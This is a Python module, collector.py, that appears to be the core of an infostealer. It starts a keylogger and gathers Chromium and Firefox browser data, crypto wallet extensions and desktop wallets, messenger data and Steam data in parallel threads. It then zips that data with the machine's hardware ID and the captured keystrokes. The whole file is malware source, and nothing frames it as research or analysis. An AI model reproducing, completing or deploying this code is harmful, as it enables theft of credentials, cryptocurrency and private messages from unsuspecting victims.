# collector.py
import threading, time
from utils import hwid, make_zip, now_ts, safe_name
from browser_chromium import collect_all_chromium
from browser_firefox import collect_firefox
from crypto_wallets import collect_extension_wallets, collect_desktop_wallets
from messenger_stealer import collect_messengers
from steam_stealer import collect_steam
from keylogger import KeyLogger

_state = {
    "running": True,
    "encrypt": False,
    "interval": 10,
    "topic": None,
    "last": None,
    "logs": [],
}

_kl = KeyLogger()

def set_running(v: bool):
    _state["running"] = v
    if v:
        _kl.start()
    else:
        _kl.stop()

def set_encrypt(v: bool):
    _state["encrypt"] = v

def set_interval(v: int):
    _state["interval"] = max(1, int(v))

def set_topic(v):
    _state["topic"] = v

def clear_logs():
    _state["logs"].clear()

def status() -> str:
    return (
        f"HWID: {hwid()}\n"
        f"running: {_state['running']}\n"
        f"encrypt: {_state['encrypt']}\n"
        f"interval: {_state['interval']} min\n"
        f"topic: {_state['topic']}\n"
        f"last: {_state['last']}\n"
        f"logs: {len(_state['logs'])}"
    )

def _run_parallel(funcs):
    res = {}
    def wrap(name, fn):
        try:
            res[name] = fn()
        except Exception as e:
            res[name] = {"error": str(e)}
    threads = [threading.Thread(target=wrap, args=(n, f)) for n, f in funcs]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return res

def collect_all() -> bytes:
    import json
    funcs = [
        ("chromium", collect_all_chromium),
        ("firefox", collect_firefox),
        ("ext_wallets", collect_extension_wallets),
        ("desk_wallets", collect_desktop_wallets),
        ("messengers", collect_messengers),
        ("steam", collect_steam),
    ]
    res = _run_parallel(funcs)
    res["hwid"] = hwid()
    res["ts"] = now_ts()
    res["keylog"] = _kl.read().decode("utf-8", errors="ignore")

    files = {}
    for k, v in res.items():
        try:
            files[f"{k}.json"] = json.dumps(v, ensure_ascii=False, default=str).encode()
        except Exception:
            files[f"{k}.bin"] = str(v).encode()
    _state["last"] = now_ts()
    return make_zip(files)
